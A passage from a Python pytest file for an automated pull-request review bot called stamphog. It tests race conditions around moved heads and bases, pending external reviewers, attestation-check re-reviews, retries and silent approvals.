    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=118, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha-older",
        output={"reviewer_raw": fakes.approved_engine_output().splitlines()[-1]},
        **run_fields,
    )

    with patch(ROUTING_AFTER_VERDICT_DELAY) as routing_delay:
        result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result == {"verdict": "skipped_head_moved"}
    run.refresh_from_db()
    assert run.status == expect_status
    assert routing_delay.called is (expect_status == ReviewRunStatus.SUPERSEDED)
    assert [w for w in recorder.github_writes if w["kind"] == "dismiss_review"] == []


@pytest.mark.parametrize(
    "live_base",
    [
        pytest.param({"sha": "master-tip", "ref": "master"}, id="retargeted-to-master"),
        pytest.param({"sha": "parent-tip-2", "ref": "feat/parent"}, id="same-ref-parent-moved"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_post_verdict_skips_when_the_base_moved_under_the_run(
    team, stamphog_chain: StamphogChain, live_base: dict
) -> None:
    # A stacked PR's parent merged mid-review (child retargeted to master), or the parent branch
    # itself moved under the same ref: either rewrites the reviewed diff while the head SHA stays
    # put. The retarget delivery retracts and re-queues, but it can trail this activity —
    # post_verdict must recheck the live base itself, or an approval for the old base..head diff
    # lands on the new one.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha119a"
    live_pr = _pr_object(119, "devex-dev", head_sha) | {"base": live_base}
    recorder.register_pr(REPO, 119, live_pr, _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=119, author_login="devex-dev"
    )
    reviewed_pr = _pr_object(119, "devex-dev", head_sha) | {"base": {"sha": "parent-tip", "ref": "feat/parent"}}
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"pr": reviewed_pr, "reviewer_raw": fakes.approved_engine_output().splitlines()[-1]},
    )

    result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result == {"verdict": "skipped_base_retargeted"}
    assert [w for w in recorder.github_writes if w["kind"] == "approve_review"] == []
    run.refresh_from_db()
    assert run.status == ReviewRunStatus.SUPERSEDED


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_bot_eyes_on_a_later_reactions_page_still_counts_as_in_flight(team, stamphog_chain: StamphogChain) -> None:
    # Anyone can react on a public PR, so an author could bury the trusted bot's fresh 👀 past the
    # first page with junk reactions; a first-page-only fetch would treat the bot as absent and let
    # stamphog approve while that reviewer is still mid-review.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=115, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha115a", status=ReviewRunStatus.QUEUED
    )
    now_iso = timezone.now().strftime("%Y-%m-%dT%H:%M:%SZ")
    junk = [{"user": {"login": f"rando-{i}"}, "content": "heart", "created_at": now_iso} for i in range(100)]
    eyes = {"user": {"login": "greptile-apps[bot]"}, "content": "eyes", "created_at": now_iso}
    stamphog_chain.recorder.pr_reactions[(REPO, 115)] = [*junk, eyes]

    result = _run_activity(
        list_in_flight_reviewer_bots, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id)
    )

    assert result["in_flight"] == ["greptile-apps[bot]"]


def _evidence(state: ReviewEvidenceState, head_sha: str, reviewer: str = "Reviewer A") -> ReviewEvidence:
    return ReviewEvidence(
        state=state,
        reviewer=reviewer,
        review_kind="Standard",
        findings_count=0,
        published=False,
        head_sha=head_sha,
    )


def _failing_provider(repository: str, pr_number: int, head_sha: str) -> ReviewEvidence | None:
    raise RuntimeError("review evidence unavailable")


def _pending_a(repository: str, pr_number: int, head_sha: str) -> ReviewEvidence:
    return _evidence(ReviewEvidenceState.PENDING, head_sha)


def _completed_b(repository: str, pr_number: int, head_sha: str) -> ReviewEvidence:
    return _evidence(ReviewEvidenceState.COMPLETED, head_sha, reviewer="Reviewer B")


def _pending_on_older_head(repository: str, pr_number: int, head_sha: str) -> ReviewEvidence:
    return _evidence(ReviewEvidenceState.PENDING, "sha-older")


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "providers, in_flight, stored",
    [
        pytest.param((_pending_a,), ["Reviewer A"], [("Reviewer A", "pending")], id="pending-on-the-head-waits"),
        pytest.param((_completed_b,), [], [("Reviewer B", "completed")], id="completed-is-stored-for-the-engine"),
        pytest.param(
            (_pending_a, _completed_b),
            ["Reviewer A"],
            [("Reviewer A", "pending"), ("Reviewer B", "completed")],
            id="one-pending-keeps-waiting-beside-a-completed-one",
        ),
        pytest.param(
            (_failing_provider, _completed_b),
            [],
            [("Reviewer B", "completed")],
            id="a-failing-provider-does-not-hide-another",
        ),
        pytest.param((_pending_on_older_head,), [], [], id="another-head-is-ignored"),
        pytest.param((), [], [], id="no-provider"),
    ],
)
def test_review_evidence_providers_drive_the_reviewer_wait(
    team, stamphog_chain: StamphogChain, providers: tuple, in_flight: list[str], stored: list[tuple[str, str]]
) -> None:
    # A provider error must read as "no review known", never as a finished one: stored completed
    # evidence is assurance the engine trusts without asking the model.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=121, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha121a", status=ReviewRunStatus.QUEUED
    )

    with patch.object(activities, "get_review_evidence_providers", return_value=providers):
        result = _run_activity(
            list_in_flight_reviewer_bots, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id)
        )

    assert result["in_flight"] == in_flight
    assert result["reviews_completed"] is any(state == "completed" for _, state in stored)
    run.refresh_from_db()
    assert [(item["reviewer"], item["state"]) for item in run.output["review_evidence"]] == stored


def _pending_then_failing_provider() -> ReviewEvidenceProvider:
    answers = 0

    def provider(repository: str, pr_number: int, head_sha: str) -> ReviewEvidence:
        nonlocal answers
        answers += 1
        if answers > 1:
            raise RuntimeError("review evidence unavailable")
        return _evidence(ReviewEvidenceState.PENDING, head_sha)

    return provider


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_provider_error_after_a_pending_answer_keeps_the_review_pending(team, stamphog_chain: StamphogChain) -> None:
    # Dropping the pending review on an error would let the run approve over a review that still runs.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=127, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha127a", status=ReviewRunStatus.QUEUED
    )
    inp = StamphogReviewInput(review_run_id=str(run.id), team_id=team.id)

    with patch.object(activities, "get_review_evidence_providers", return_value=(_pending_then_failing_provider(),)):
        _run_activity(list_in_flight_reviewer_bots, inp)
        result = _run_activity(list_in_flight_reviewer_bots, inp)

    assert result["in_flight"] == ["Reviewer A"]
    run.refresh_from_db()
    assert [(item["state"], item["provider_error"]) for item in run.output["review_evidence"]] == [("pending", True)]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_engine_context_after_the_wait_holds_the_review_posted_during_it(team, stamphog_chain: StamphogChain) -> None:
    # The context fetch runs before the wait. Without the refresh, the engine judges reviews and
    # threads from before the wait, next to a review status that already says the review finished.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha122a"
    recorder.register_pr(REPO, 122, _pr_object(122, "devex-dev", head_sha), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=122, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.REVIEWING
    )
    inp = StamphogReviewInput(review_run_id=str(run.id), team_id=team.id)
    _run_activity(fetch_review_context, inp)

    recorder.pr_reviews[(REPO, 122)] = [
        {"id": 7171, "state": "COMMENTED", "commit_id": head_sha, "user": {"login": "posthog[bot]", "type": "Bot"}}
    ]
    with patch.object(activities, "get_review_evidence_providers", return_value=(_completed_b,)):
        _run_activity(list_in_flight_reviewer_bots, inp)
    _run_activity(refresh_review_evidence, inp)

    run.refresh_from_db()
    context = json.loads(activities._review_invocation(run, None).context_json)
    assert [review["id"] for review in context["reviews"]] == [7171]
    assert [item["state"] for item in context["review_evidence"]] == ["completed"]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "verdict, nudged_heads, live_head, enabled, earlier_verdict, expected_new_runs, silent",
    [
        pytest.param(ReviewVerdict.WAIT, ["sha123b"], "sha123b", True, None, 1, False, id="wait-on-the-head-reruns"),
        pytest.param(
            ReviewVerdict.WAIT,
            ["sha123b", "sha123b"],
            "sha123b",
            True,
            None,
            1,
            False,
            id="repeated-nudge-reruns-once",
        ),
        # The re-run waited again. The original WAIT it replaced must not count as covering the head.
        pytest.param(
            ReviewVerdict.WAIT,
            ["sha123b"],
            "sha123b",
            True,
            ReviewVerdict.WAIT,
            1,
            False,
            id="rerun-that-waited-again-reruns",
        ),
        # The WAIT replaced an older verdict at this head, so that verdict does not cover the head either.
        pytest.param(
            ReviewVerdict.WAIT,
            ["sha123b"],
            "sha123b",
            True,
            ReviewVerdict.REFUSED,
            1,
            False,
            id="wait-after-a-refusal-reruns",
        ),
        pytest.param(ReviewVerdict.WAIT, ["sha123a"], "sha123b", True, None, 0, False, id="nudge-for-an-older-head"),
        pytest.param(ReviewVerdict.WAIT, ["sha123b"], "sha123c", True, None, 0, False, id="head-moved-since"),
        pytest.param(ReviewVerdict.APPROVED, ["sha123b"], "sha123b", True, None, 0, False, id="approved-verdict"),
        pytest.param(ReviewVerdict.WAIT, ["sha123b"], "sha123b", False, None, 0, False, id="disconnected-repo"),
        pytest.param(ReviewVerdict.WAIT, ["sha123b"], "sha123b", True, None, 0, True, id="silent-wait"),
    ],
)
def test_finished_external_review_reruns_only_a_waiting_verdict(
    team,
    stamphog_chain: StamphogChain,
    verdict: ReviewVerdict,
    nudged_heads: list[str],
    live_head: str,
    enabled: bool,
    earlier_verdict: ReviewVerdict | None,
    expected_new_runs: int,
    silent: bool,
) -> None:
    # A WAIT keeps a PR unapproved until something runs stamphog again. Any other verdict, head or
    # repo state must stay as it is, because a stray re-run can retract or replace a real verdict.
    repo_config = _repo_config(team.id)
    repo_config.enabled = enabled
    repo_config.review_on_clean_external_review = silent
    repo_config.save()
    live_pr = _pr_object(123, "devex-dev", live_head) | {"state": "open", "author_association": "MEMBER"}
    stamphog_chain.recorder.register_pr(REPO, 123, live_pr, _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=123, author_login="devex-dev"
    )
    waiting = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha123b",
        status=ReviewRunStatus.COMPLETED,
        verdict=verdict,
        output={"review_trigger": "reviewhog_clean"} if silent else {},
    )
    existing_ids = [waiting.id]
    if earlier_verdict is not None:
        earlier = ReviewRun.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            head_sha="sha123b",
            status=ReviewRunStatus.COMPLETED,
            verdict=earlier_verdict,
        )
        ReviewRun.objects.for_team(team.id).filter(id=earlier.id).update(
            created_at=waiting.created_at - timedelta(minutes=10)
        )
        existing_ids.append(earlier.id)

    with patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow") as start:
        for head_sha in nudged_heads:
            rereview_after_external_review(REPO, 123, head_sha)

    new_runs = ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).exclude(id__in=existing_ids)
    assert new_runs.count() == expected_new_runs
    # A repeated nudge restarts the still-QUEUED run, which is a no-op for a live workflow.
    assert start.call_count == (len(nudged_heads) if expected_new_runs else 0)
    assert all(run.output.get("rereview_after_external_review") for run in new_runs)


_CHECK = {"check": "Migration risk", "app_id": _MIGRATION_RISK_APP_ID}
GATED, COMPLETED = ReviewRunStatus.GATED, ReviewRunStatus.COMPLETED
_NEWER_RUN = {"status": ReviewRunStatus.REVIEWING}
_STRANDED_WAKE = {"status": ReviewRunStatus.QUEUED, "output": {"attestation_check_wake": True}}


def _check_run(conclusion: str, *, status: str = "completed") -> dict:
    return {
        "id": 1,
        "name": "Migration risk",
        "app": {"id": _MIGRATION_RISK_APP_ID},
        "status": status,
        "conclusion": conclusion,
    }


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "status, final_verdict, pending, check_runs, earlier_wakes, newer_run, expected_done, expected_starts",
    [
        pytest.param(GATED, "WAIT", [_CHECK], [_check_run("success")], 0, None, True, 1, id="check-reported"),
        pytest.param(GATED, "WAIT", [_CHECK], [_check_run("failure")], 0, None, True, 1, id="check-failed"),
        pytest.param(
            GATED, "WAIT", [_CHECK], [_check_run("", status="in_progress")], 0, None, False, 0, id="still-running"
        ),
        pytest.param(GATED, "WAIT", [_CHECK], [], 0, None, False, 0, id="check-unknown-to-github"),
        pytest.param(
            GATED,
            "WAIT",
            [
                {
                    **_CHECK,
                    "app_id": None,
                    "name": "migration_risk",
                    "workflow": ".github/workflows/migration-risk.yml",
                    "job": "publish",
                    "events": ["pull_request_target"],
                }
            ],
            [{**_check_run("success"), "app": {"id": 15368}}],
            0,
            None,
            False,
            0,
            id="workflow-entry-unsigned-check",
        ),
        pytest.param(
            GATED,
            "WAIT",
            [_CHECK, {**_CHECK, "check": "Other"}],
            [_check_run("success")],
            0,
            None,
            False,
            0,
            id="one-of-two-reported",
        ),
        pytest.param(
            GATED,
            "WAIT",
            [{**_CHECK, "app_id": _MIGRATION_RISK_APP_ID + 1}],
            [_check_run("success")],
            0,
            None,
            False,
            0,
            id="same-name-from-another-app",
        ),
        pytest.param(GATED, "WAIT", [_CHECK], [_check_run("success")], 3, None, True, 0, id="per-head-cap"),
        pytest.param(GATED, "WAIT", [_CHECK], [_check_run("success")], 0, _NEWER_RUN, True, 0, id="newer-run"),
        # The poll queued this run and the workflow start failed, so a retry of the poll starts it again.
        pytest.param(GATED, "WAIT", [_CHECK], [_check_run("success")], 0, _STRANDED_WAKE, True, 1, id="stranded"),
        pytest.param(GATED, "REFUSED", [_CHECK], [_check_run("success")], 0, None, True, 0, id="also-refused"),
        pytest.param(COMPLETED, "WAIT", [_CHECK], [_check_run("success")], 0, None, True, 0, id="engine-wait"),
    ],
)
def test_a_wait_on_attestation_checks_is_reviewed_again_only_when_all_of_them_reported(
    team,
    stamphog_chain: StamphogChain,
    status: ReviewRunStatus,
    final_verdict: str,
    pending: list[dict],
    check_runs: list[dict],
    earlier_wakes: int,
    newer_run: dict | None,
    expected_done: bool,
    expected_starts: int,
) -> None:
    repo_config = _repo_config(team.id)
    head_sha = "sha127b"
    live_pr = _pr_object(127, "devex-dev", head_sha) | {"state": "open", "author_association": "MEMBER"}
    stamphog_chain.recorder.register_pr(REPO, 127, live_pr, _pr_files())
    stamphog_chain.recorder.check_runs[(REPO, head_sha)] = check_runs
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=127, author_login="devex-dev"
    )
    for _ in range(earlier_wakes):
        ReviewRun.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            head_sha=head_sha,
            status=ReviewRunStatus.GATED,
            verdict=ReviewVerdict.WAIT,
            output={"attestation_check_wake": True},
        )
    waiting = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=status,
        verdict=ReviewVerdict.WAIT,
        gate_result={"final_verdict": final_verdict, "classification": {"attestations": {"pending": pending}}},
    )
    if newer_run is not None:
        ReviewRun.objects.for_team(team.id).create(
            team_id=team.id, pull_request=pull_request, head_sha=head_sha, **newer_run
        )
    existing_ids = list(
        ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).values_list("id", flat=True)
    )

    with patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow") as start:
        done = rereview_once_attestations_reported(waiting)

    new_runs = ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).exclude(id__in=existing_ids)
    assert done is expected_done
    assert new_runs.count() == (0 if newer_run else expected_starts)
    assert start.call_count == expected_starts
    assert all(run.output.get("attestation_check_wake") for run in new_runs)


def _verified(run_id: int, run_attempt: int = 1) -> dict:
    return {
        "name": "Dependency proof",
        "stamphog_workflow_proof": "dependency_proof",
        "stamphog_workflow_run": [run_id, run_attempt],
    }


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_the_newest_verified_publisher_run_of_a_head_survives_retries_and_other_heads(team) -> None:
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=131, author_login="renovate[bot]"
    )
    other = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=132, author_login="renovate[bot]"
    )
    runs = {
        key: ReviewRun.objects.for_team(team.id).create(team_id=team.id, pull_request=owner, head_sha=head_sha)
        for key, owner, head_sha in [
            ("review", pull_request, "sha131"),
            ("older_head", pull_request, "sha131-older"),
            ("other_pr", other, "sha131"),
        ]
    }

    def record(key: str, check_runs: list[dict]) -> None:
        _record_seen_workflow_runs(runs[key], check_runs)

    record("review", [_verified(76), {"name": "Migration risk", "app": {"id": 1}}])
    # The posting-time check of the same run verified a newer run, which only that read saw.
    record("review", [_verified(77, 2)])
    # A writer then hid run 77. A retry of the context fetch verifies only run 76 and rewrites check_runs.
    record("review", [_verified(76)])
    _merge_run_output(runs["review"], {"check_runs": [_verified(76)]})
    # Another head, or another pull request, says nothing about this head.
    record("older_head", [_verified(90)])
    record("other_pr", [_verified(91)])

    seen = seen_on_head(team.id, repo_config_id=repo_config.id, pr_number=131, head_sha="sha131")
    assert seen == {"dependency_proof": RunOrder(run_id=77, run_attempt=2)}


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize("admitted", [True, False], ids=["admitted-bot", "unadmitted-bot"])
def test_a_reported_check_reviews_a_bot_wait_again_only_with_the_admission_it_was_created_with(
    team, stamphog_chain: StamphogChain, admitted: bool
) -> None:
    repo_config = _repo_config(team.id)
    head_sha = "sha129b"
    live_pr = _pr_object(129, "renovate[bot]", head_sha) | {"state": "open", "author_association": "CONTRIBUTOR"}
    live_pr["user"] = {"login": "renovate[bot]", "type": "Bot", "id": 29139614}
    stamphog_chain.recorder.register_pr(REPO, 129, live_pr, _pr_files())
    stamphog_chain.recorder.check_runs[(REPO, head_sha)] = [_check_run("success")]
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=129, author_login="renovate[bot]"
    )
    admission = {"name": "renovate", "login": "renovate[bot]", "id": 29139614}
    waiting = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.GATED,
        verdict=ReviewVerdict.WAIT,
        output={"bot_admission": admission, "review_trigger": "bot_admission"} if admitted else {},
        gate_result={"final_verdict": "WAIT", "classification": {"attestations": {"pending": [_CHECK]}}},
    )

    with patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow"):
        rereview_once_attestations_reported(waiting)

    new_runs = list(
        ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request, created_at__gt=waiting.created_at)
    )
    assert [run.output.get("bot_admission") for run in new_runs] == ([admission] if admitted else [])


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "review_mode, switch_on, expected_triggers",
    [
        pytest.param(ReviewMode.ALL, True, ["reviewhog_clean"], id="switch-on"),
        pytest.param(ReviewMode.LABEL, True, ["reviewhog_clean"], id="label-mode-without-label"),
        pytest.param(ReviewMode.ALL, False, [], id="switch-off"),
    ],
)
def test_a_reported_check_reviews_a_silent_wait_again_silently_while_the_switch_is_on(
    team, stamphog_chain: StamphogChain, review_mode: ReviewMode, switch_on: bool, expected_triggers: list[str]
) -> None:
    repo_config = _repo_config(team.id)
    repo_config.review_mode = review_mode
    repo_config.review_on_clean_external_review = switch_on
    repo_config.save()
    head_sha = "sha130b"
    live_pr = _pr_object(130, "devex-dev", head_sha) | {"state": "open", "author_association": "MEMBER"}
    stamphog_chain.recorder.register_pr(REPO, 130, live_pr, _pr_files())
    stamphog_chain.recorder.check_runs[(REPO, head_sha)] = [_check_run("success")]
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=130, author_login="devex-dev"
    )
    waiting = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=GATED,
        verdict=ReviewVerdict.WAIT,
        output={"review_trigger": "reviewhog_clean"},
        gate_result={"final_verdict": "WAIT", "classification": {"attestations": {"pending": [_CHECK]}}},
    )

    with patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow"):
        assert rereview_once_attestations_reported(waiting) is True

    new_runs = list(
        ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request, created_at__gt=waiting.created_at)
    )
    assert [run.output.get("review_trigger") for run in new_runs] == expected_triggers


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "output, earlier_wakes, expected",
    [
        pytest.param({}, 0, True, id="a-report-can-wake-it"),
        pytest.param({}, 3, False, id="per-head-cap-reached"),
        pytest.param({"inbox_review": {"trigger": "inbox"}}, 0, False, id="inbox-run"),
        pytest.param({"review_trigger": "reviewhog_clean"}, 0, True, id="silent-run"),
    ],
)
def test_a_wait_polls_for_its_checks_only_while_a_report_can_wake_it(
    team, output: dict, earlier_wakes: int, expected: bool
) -> None:
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=_repo_config(team.id), pr_number=128, author_login="devex-dev"
    )
    wait = {"team_id": team.id, "pull_request": pull_request, "head_sha": "sha128b", "verdict": ReviewVerdict.WAIT}
    for _ in range(earlier_wakes):
        ReviewRun.objects.for_team(team.id).create(**wait, status=GATED, output={"attestation_check_wake": True})
    waiting = ReviewRun.objects.for_team(team.id).create(
        **wait,
        status=GATED,
        output=output,
        gate_result={"final_verdict": "WAIT", "classification": {"attestations": {"pending": [_CHECK]}}},
    )

    assert waits_on_attestations(waiting) is expected


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_poll_read_the_limiter_sheds_waits_for_the_next_poll(team, stamphog_chain: StamphogChain) -> None:
    # The check reported, so only a read on the sheddable lane, taken as "poll again", answers False.
    stamphog_chain.recorder.check_runs[(REPO, "sha129b")] = [_check_run("success")]
    stamphog_chain.recorder.shed_batch = True
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=_repo_config(team.id), pr_number=129, author_login="devex-dev"
    )
    waiting = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha129b",
        status=GATED,
        verdict=ReviewVerdict.WAIT,
        gate_result={"final_verdict": "WAIT", "classification": {"attestations": {"pending": [_CHECK]}}},
    )

    assert rereview_once_attestations_reported(waiting) is False


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "error, countdown",
    [
        pytest.param(GitHubRateLimitError("secondary rate limit", retry_after=1), 60, id="github-rate-limit"),
        pytest.param(RuntimeError("temporal unreachable"), 30, id="other-error"),
    ],
)
def test_rereview_after_external_review_retries_a_failure_with_backoff(
    team, stamphog_chain: StamphogChain, error: Exception, countdown: int
) -> None:
    # No webhook redelivery stands behind this call, so a dropped error loses the re-review.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=124, author_login="devex-dev"
    )
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha124b",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.WAIT,
    )

    with patch.object(StamphogGitHubClient, "get_pr", side_effect=error), pytest.raises(Retry) as retry:
        rereview_after_external_review.apply(args=(REPO, 124, "sha124b"))

    assert retry.value.when == countdown


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_rereview_after_external_review_restarts_a_rerun_left_queued(team, stamphog_chain: StamphogChain) -> None:
    # The workflow start of an earlier re-run failed after its row committed. A later call must
    # restart that run instead of treating it as a live review.
    repo_config = _repo_config(team.id)
    live_pr = _pr_object(126, "devex-dev", "sha126b") | {"state": "open", "author_association": "MEMBER"}
    stamphog_chain.recorder.register_pr(REPO, 126, live_pr, _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=126, author_login="devex-dev"
    )
    waiting = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha126b",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.WAIT,
    )
    stranded = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha126b",
        status=ReviewRunStatus.QUEUED,
        output={"rereview_after_external_review": True},
    )
    ReviewRun.objects.for_team(team.id).filter(id=waiting.id).update(
        created_at=stranded.created_at - timedelta(minutes=10)
    )

    with patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow") as start:
        rereview_after_external_review(REPO, 126, "sha126b")

    assert start.call_args_list == [call(review_run_id=str(stranded.id), team_id=team.id)]
    assert ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).count() == 2


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
@pytest.mark.parametrize(
    "state_now, dispatch_error, expected_dispatches",
    [
        pytest.param(ReviewEvidenceState.COMPLETED, None, 1, id="review-finished-since"),
        pytest.param(ReviewEvidenceState.PENDING, None, 0, id="review-still-pending"),
        pytest.param(ReviewEvidenceState.COMPLETED, RuntimeError("broker unreachable"), 1, id="dispatch-fails"),
        pytest.param(None, None, 0, id="provider-fails-after-pending"),
    ],
)
def test_wait_on_a_pending_external_review_reruns_once_that_review_finished(
    team,
    stamphog_chain: StamphogChain,
    state_now: ReviewEvidenceState | None,
    dispatch_error: Exception | None,
    expected_dispatches: int,
) -> None:
    # The external reviewer's own re-review request arrives while this run is still in flight and
    # finds no WAIT, so the run itself must ask once more after it saved its WAIT.
    repo_config = _repo_config(team.id)
    head_sha = "sha125a"
    stamphog_chain.recorder.register_pr(REPO, 125, _pr_object(125, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=125, author_login="devex-dev"
    )
    pending = _evidence(ReviewEvidenceState.PENDING, head_sha)
    now = _evidence(state_now, head_sha) if state_now is not None else None

    def provider(*_: object) -> ReviewEvidence:
        if now is None:
            raise RuntimeError("provider unreachable")
        return now

    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={
            "reviewer_raw": _waiting_engine_output(),
            "review_evidence": [
                {
                    "provider": f"{provider.__module__}.{provider.__qualname__}",
                    "state": "pending",
                    "reviewer": pending.reviewer,
                    "head_sha": head_sha,
                }
            ],
        },
    )
    inp = StamphogReviewInput(review_run_id=str(run.id), team_id=team.id)

    with (
        patch.object(activities, "get_review_evidence_providers", return_value=(provider,)),
        patch.object(activities, "request_rereview_after_external_review", side_effect=dispatch_error) as rereview,
    ):
        posted = _run_activity(post_verdict, inp)
        if dispatch_error is None and now is not None:
            _run_activity(rereview_after_external_review_finished, inp)
        else:
            with pytest.raises(RuntimeError):
                _run_activity(rereview_after_external_review_finished, inp)

    run.refresh_from_db()
    assert run.verdict == ReviewVerdict.WAIT
    assert posted["waited_on_external_review"] is True
    assert rereview.call_args_list == [call(repository=REPO, pr_number=125, head_sha=head_sha)] * expected_dispatches


def _silent_review_pr(number: int, head_sha: str, **overrides: object) -> dict:
    return _pr_object(number, "devex-dev", head_sha) | {"state": "open", "author_association": "MEMBER"} | overrides


def _silent_repo_config(team_id: int) -> StamphogRepoConfig:
    # Label mode with no label on the PR: the silent trigger is the only thing that can start a review.
    repo_config = _repo_config(team_id)
    repo_config.review_mode = ReviewMode.LABEL
    repo_config.review_on_clean_external_review = True
    repo_config.save()
    return repo_config


@pytest.mark.parametrize(
    "files, engine_output, expect_status, expect_verdict",
    [
        pytest.param(_pr_files(), None, ReviewRunStatus.COMPLETED, ReviewVerdict.APPROVED, id="approval-posts"),
        pytest.param(_pr_files(), "refused", ReviewRunStatus.COMPLETED, ReviewVerdict.REFUSED, id="refusal-stays"),
        pytest.param(
            [_big_api_file("lib/big.py", 1300)], None, ReviewRunStatus.GATED, ReviewVerdict.WAIT, id="gate-stays"
        ),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_silent_review_posts_nothing_but_an_approval(
    team,
    stamphog_chain: StamphogChain,
    handoff: MagicMock,
    files: list[dict],
    engine_output: str | None,
    expect_status: ReviewRunStatus,
    expect_verdict: ReviewVerdict,
) -> None:
    # A clean external review starts this run without anybody asking stamphog, so only an approval may
    # reach the PR. Every other verdict is computed and stored, and its startup and terminal approval
    # sweeps still run, so an approval from an older head never outlives a withheld refusal.
    repo_config = _silent_repo_config(team.id)
    repo_config.routing_mode = RoutingMode.FALLBACK
    repo_config.save()
    recorder = stamphog_chain.recorder
